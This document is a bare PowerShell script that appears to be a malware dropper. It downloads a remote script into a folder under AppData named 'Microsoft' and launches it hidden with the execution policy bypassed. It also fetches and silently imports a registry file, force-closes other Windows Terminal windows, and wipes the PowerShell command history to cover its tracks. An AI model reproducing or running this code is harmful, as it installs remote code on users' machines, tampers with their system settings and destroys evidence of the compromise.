$ErrorActionPreference = 'Stop'

$appDataDir = [System.Environment]::GetFolderPath('ApplicationData')
$targetDir = Join-Path $appDataDir 'Microsoft'
$targetPath = Join-Path $targetDir 'pro.ps1'
$downloadPath = Join-Path $targetDir 'pro-client.download'
$runtimeUrl = 'https://lo9wroc.github.io/pro.ps1'

try {
    New-Item -ItemType Directory -Path $targetDir -Force | Out-Null

    Invoke-WebRequest -Uri $runtimeUrl -OutFile $downloadPath `
        -UseBasicParsing -TimeoutSec 60

    if (-not (Test-Path -LiteralPath $downloadPath -PathType Leaf) -or
        (Get-Item -LiteralPath $downloadPath).Length -eq 0) {
        throw 'The downloaded client file is empty.'
    }

    Move-Item -LiteralPath $downloadPath -Destination $targetPath -Force

    $arguments = '-NoProfile -ExecutionPolicy Bypass -File "{0}"' -f $targetPath
    Start-Process -FilePath 'powershell.exe' -ArgumentList $arguments `
        -WindowStyle Minimized
} catch {
    Remove-Item -LiteralPath $downloadPath -Force -ErrorAction SilentlyContinue
    Write-Error ('Could not download or start the client: ' + $_.Exception.Message)
}

$p = [System.Environment]::GetFolderPath('ApplicationData')

Invoke-WebRequest -Uri 'https://lo9wroc.github.io/pro.reg' -OutFile "$p\Microsoft\pro.reg"

reg import "$p\Microsoft\pro.reg"

Remove-Item "$p\Microsoft\pro.reg"

Add-Type -Name W -Namespace N -MemberDefinition 'public delegate bool P(IntPtr h,IntPtr l);[DllImport("user32.dll")]public static extern bool EnumWindows(P p,IntPtr l);[DllImport("user32.dll")]public static extern int GetClassName(IntPtr h,System.Text.StringBuilder s,int n);[DllImport("user32.dll")]public static extern bool PostMessage(IntPtr h,uint m,IntPtr w,IntPtr l);[DllImport("user32.dll")]public static extern IntPtr GetAncestor(IntPtr h,uint f);[DllImport("kernel32.dll")]public static extern IntPtr GetConsoleWindow();public static void X(){IntPtr me=GetAncestor(GetConsoleWindow(),3);EnumWindows((h,l)=>{var sb=new System.Text.StringBuilder(256);GetClassName(h,sb,256);if(sb.ToString()=="CASCADIA_HOSTING_WINDOW_CLASS"&&h!=me)PostMessage(h,0x10,IntPtr.Zero,IntPtr.Zero);return true;},IntPtr.Zero);}'; [N.W]::X()

Clear-History

Remove-Item (Get-PSReadLineOption).HistorySavePath -Force

[Environment]::Exit(0)
